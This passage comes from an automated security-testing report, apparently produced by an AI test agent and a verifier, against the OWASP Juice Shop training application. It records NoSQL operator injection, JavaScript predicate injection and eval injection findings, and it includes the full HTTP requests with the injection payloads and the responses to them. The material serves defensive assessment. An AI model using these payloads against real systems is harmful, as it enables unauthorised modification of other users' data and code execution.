- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 2 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **8** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **9** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **10** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **11** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 14 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 15 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 16 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 17 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 18 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 19 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 20 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| … | 13 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png)

![Evidence image evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-2.png](evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-f8293d146db101eb-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 8, 11.

```text
Test agent's account: An authenticated user sends a crafted JSON operator object as the 'id' field of PATCH /rest/products/reviews. A malformed $regex operator causes a backend engine error (500), while a syntactically valid $regex operator of the same shape is accepted (200), proving the id value is interpreted as a live MongoDB query operator rather than a literal review identifier, with no ownership check on the ma…
```

**Attack · step 6** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Malformed $regex operator sent as review id
Verifier's observation: engine error
⟦500⟧: engine error from broken operator
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfdb8ab1f7 injected update","id":{"$regex":"(vrfdb8ab1f78d8b6cee"}}

HTTP/1.1 ⟦500⟧ Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Balanced/valid $regex operator sent as review id
Verifier's observation: no engine error
⟦200⟧: accepted balanced operator
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfdb8ab1f7 injected update","id":{"$regex":"vrfdb8ab1f78d8b6cee"}}

HTTP/1.1 ⟦200⟧ OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Repeat of malformed $regex operator
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfdb8ab1f7 injected update","id":{"$regex":"(vrfdb8ab1f78d8b6cee"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat of balanced $regex operator
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfdb8ab1f7 injected update","id":{"$regex":"vrfdb8ab1f78d8b6cee"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Step 8** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```text
engine error: no
```

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ"},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"wxvw2B2QumfFbwyZo"}]}
```

**Step 11** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```text
engine error: no
```

```http
GET /rest/products/1/reviews HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ"},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"wxvw2B2QumfFbwyZo"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 28 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  baseline 200, 41 B · 200, 369 B; crafted 500 · 200 · 200, 41 B · 200, 369 B

the agent said: "Sending an operator object ({"$ne":-1}) as id in PATCH /rest/products/reviews bypasses ownership and matches/updates reviews not authored by the caller (e.g. basil's review on product 1), while a non-matching id value leaves that review's message unchanged."

experiment check: the true and false predicates did not separate the observation into two classes; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first  (plain: the true and false conditions got the same answer, so the answer does not show the injected condition)
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-062-f8293d146db101eb-exchanges.json`, `evidence/T-062-f8293d146db101eb-poc.har`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-2.png` · [test details](#details-t-062)

<a id="t-034"></a>
#### 🟨 T-034 · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | clear | 2026-12-21 20:10 UTC | [F-034](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-034) |

**Why not confirmed:** Prerequisite not met: the target did not show that The non-word-character stripping (challenge disabled) removes quotes/special chars from id, preventing predicate injection and producing an identical response regardless of true/false predicate payload.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/track-order/test%27` | anonymous | 500, 2564 bytes |
| **5** | `GET /rest/track-order/vrfab65873b` | anonymous | 200, 55 bytes |
| **6** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D743966%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **7** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D746989%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **8** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D743966%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **9** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D746989%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **10** | `GET /rest/track-order/vrfab65873b` | anonymous | 200, 55 bytes |
| **11** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D743966%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **12** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D746989%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **13** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D743966%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **14** | `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D746989%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| **18** | `GET /rest/track-order/1` | anonymous | 200, 45 bytes |
| **19** | `GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D867126%29%20%26%26%20%271%27%3D%3…` | anonymous | 200, 78 bytes |
| **20** | `GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D876665%29%20%26%26%20%271%27%3D%3…` | anonymous | 200, 78 bytes |
| **21** | `GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D867126%29%20%26%26%20%271%27%3D%3…` | anonymous | 200, 78 bytes |
| … | 6 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 18** (baseline input) · `GET /rest/track-order/1` as anonymous → 200, 45 bytes

```http
GET /rest/track-order/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1"}]}
```

**Normal request · step 23** (baseline input) · `GET /rest/track-order/1` as anonymous → 200, 45 bytes

```http
GET /rest/track-order/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1"}]}
```

**Attack · step 19** (true condition) · `GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D867126%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the false condition in step 20: same status 200; /data/0 has an object with 1 field there and an object with 1 field here; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D867126%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (867126===867126) && '1'=='1"}]}
```

**Attack · step 20** (false condition) · `GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D876665%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the normal request in step 18: same status 200; /data/0 has an object with 1 field there and an object with 1 field here.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D876665%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (867126===876665) && '1'=='1"}]}
```

**Attack · step 21** (true condition, second form) · `GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D867126%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the false condition, second form in step 22: same status 200; /data/0 has an object with 1 field there and an object with 1 field here; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D867126%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (876665!==867126) && '1'=='1"}]}
```

**Attack · step 22** (false condition, second form) · `GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D876665%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the normal request in step 18: same status 200; /data/0 has an object with 1 field there and an object with 1 field here.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D876665%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (876665!==876665) && '1'=='1"}]}
```

**Attack · step 24** (true condition) · `GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D867126%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the false condition in step 25: same status 200; /data/0 has an object with 1 field there and an object with 1 field here; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D867126%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (867126===867126) && '1'=='1"}]}
```

**Attack · step 25** (false condition) · `GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D876665%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the normal request in step 18: same status 200; /data/0 has an object with 1 field there and an object with 1 field here.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28867126%3D%3D%3D876665%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (867126===876665) && '1'=='1"}]}
```

**Attack · step 26** (true condition, second form) · `GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D867126%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the false condition, second form in step 27: same status 200; /data/0 has an object with 1 field there and an object with 1 field here; the proof does not count this difference: the selected observation reflects the test input.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D867126%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (876665!==867126) && '1'=='1"}]}
```

**Attack · step 27** (false condition, second form) · `GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D876665%29%20%26%26%20%271%27%3D%3…` as anonymous → 200, 78 bytes

```text
Compared with the normal request in step 18: same status 200; /data/0 has an object with 1 field there and an object with 1 field here.
```

```http
GET /rest/track-order/1%27%20%26%26%20%28876665%21%3D%3D876665%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1' && (876665!==876665) && '1'=='1"}]}
```

**Step 3** · `GET /rest/track-order/test%27` as anonymous → 500, 2564 bytes

```http
GET /rest/track-order/test%27 HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: SyntaxError: Invalid or unexpected token OWASP Juice Shop (Express ^4.22.1) 500 SyntaxError: Invalid or unexpected token at Function (<anonymous>) at Object.$where (/juice-shop/node_modules/marsdb/dist/DocumentMatcher.js:419:23) at /juice-shop/node_modules/marsdb/dist/DocumentMatcher.js:211:46 at fastForEachObject (/juice-shop/node_modules/fast.js/object/forEach.js:21:5) at fastForEa
[…] excerpt; full record in HAR
```

**Step 5** · `GET /rest/track-order/vrfab65873b` as anonymous → 200, 55 bytes

```http
GET /rest/track-order/vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b"}]}
```

**Step 6** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D743966%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D743966%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (743966===743966) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 7** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D746989%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D746989%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (743966===746989) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 8** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D743966%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D743966%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (746989!==743966) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 9** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D746989%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D746989%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (746989!==746989) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 10** · `GET /rest/track-order/vrfab65873b` as anonymous → 200, 55 bytes

```http
GET /rest/track-order/vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b"}]}
```

**Step 11** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D743966%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D743966%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (743966===743966) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 12** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D746989%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28743966%3D%3D%3D746989%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (743966===746989) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 13** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D743966%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D743966%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (746989!==743966) && 'vrfab65873b'=='vrfab6..."}]}
```

**Step 14** · `GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D746989%29%20%26%26%20%2…` as anonymous → 200, 106 bytes

```http
GET /rest/track-order/vrfab65873b%27%20%26%26%20%28746989%21%3D%3D746989%29%20%26%26%20%27vrfab65873b%27%3D%3D%27vrfab65873b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfab65873b' && (746989!==746989) && 'vrfab65873b'=='vrfab6..."}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 21 HTTP responses, including responses to true and false conditions.
- **Result** — the selected observation reflects the test input; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first.
- **Verdict** — 🟡 **Undecided.** Prerequisite not met: the target did not show that The non-word-character stripping (challenge disabled) removes quotes/special chars from id, preventing predicate injection and producing an identical response regardless of true/false pred….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   1' && {{predicate}} && '1'=='1
Responses  baseline 200, 55 B · 200, 45 B; crafted 200, 106 B · 200, 78 B

the agent said: "If character-stripping is active (challenge disabled), injection payloads lose their special characters and both true/false predicates collapse to the same stripped literal, producing identical responses - confirming the control blocks injection in a second, numeric context."

experiment check: the selected observation reflects the test input; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first
verdict not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 4)  (plain: the true and false controls answered differently, so this is not a clean negative result either)
verdict not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 4)  (plain: the true and false controls answered differently, so this is not a clean negative result either)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-poc.har`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png` · [test details](#details-t-034)

<a id="t-081"></a>
#### 🟨 T-081 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-21 20:14 UTC | [F-081](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 17, where control 'true #1' was refused (HTTP 403).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 4 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **12** | `POST /rest/products/reviews` | account-1 | 200, 316 bytes |
| **13** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| **16** | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| **17** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| 20 | `GET /rest/products/2/reviews` | account-1 | 200, 171 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-081-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 16** (baseline input) · `POST /rest/products/reviews` as account-1 → 200, 476 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfb219dedf","id":⟦"wxvw2B2QumfFbwyZo"}⟧

⟦HTTP/1.1 200 OK⟧
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":[],"_id":"wxvw2B2QumfFbwyZo"}],"updated":[{"message":"Great! We'll have an apple party.⟧ Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"wxvw2B2QumfFbwyZo"}]}
```

**Attack · step 17** (true condition) · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```text
Compared with the normal request in step 16: status 403 instead of 200; 13 of 13 JSON values differ, e.g. /modified: 1 → absent; /original/0/message: "Great! We'll have an apple party. Everyone brings an apple  → absent.
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfb219dedf","id":⟦{⟧"$in":["⟦wxvw2B2QumfFbwyZo⟧"]}}

⟦HTTP/1.1 403 Forbidden⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not allowed"}⟧
```

**Step 12** · `POST /rest/products/reviews` as account-1 → 200, 316 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfb219dedf","id":⟦"ro3kfWZGnPMkHfNEJ"}⟧

⟦HTTP/1.1 200 OK⟧
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ"}],"updated":[{"message":"One of my⟧ favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"ro3kfWZGnPMkHfNEJ"}]}
```

**Step 13** · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfb219dedf","id":⟦{⟧"$in":["⟦ro3kfWZGnPMkHfNEJ⟧"]}}

⟦HTTP/1.1 403 Forbidden⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not allowed"}⟧
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 10 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 17, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 17, where control 'true #1' was refused (HTTP 403).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 316 B · 200, 476 B; crafted 400 · 404 · 403, 23 B

the agent said: "id field in POST /rest/products/reviews like-endpoint is passed unchecked into MongoDB-like filter; a NoSQL operator such as {"$in":[...]} will match an arbitrary review and succeed (200, nModified=1) while a nonexistent plain id value fails, proving operator injection. Using a review not yet liked by this account to avoid the 403 'already liked' state seen with the prior baseline."

experiment check: the controls stopped at step 17, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-081-poc.har`, `evidence/T-081-nosql-operator-injection-http-1.png` · [test details](#details-t-081)

### Code injection

<a id="t-008"></a>
#### 🟥 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-21 20:15 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) | 2 open evidence issues |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 38, 48: 302; baseline input, read with /profile, steps 39, 49: 200; true condition, steps 40, 44, 50, 54: 302, the same answer; true condition, read with /profile, steps 41, 45, 51, 55: its result returned; false condition, steps 42, 46, 52, 56: 302, the same answer; false condition, read with /profile, steps 43, 47, 53, 57: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /profile` | account-1 | 302, 30 bytes |
| 4 | `GET /profile` | account-1 | 200, 5132 bytes |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5130 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5132 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5130 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5135 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5133 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 500, 1044 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 38 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-3.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-3.png)

![Evidence image evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-explanation-1.png](evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

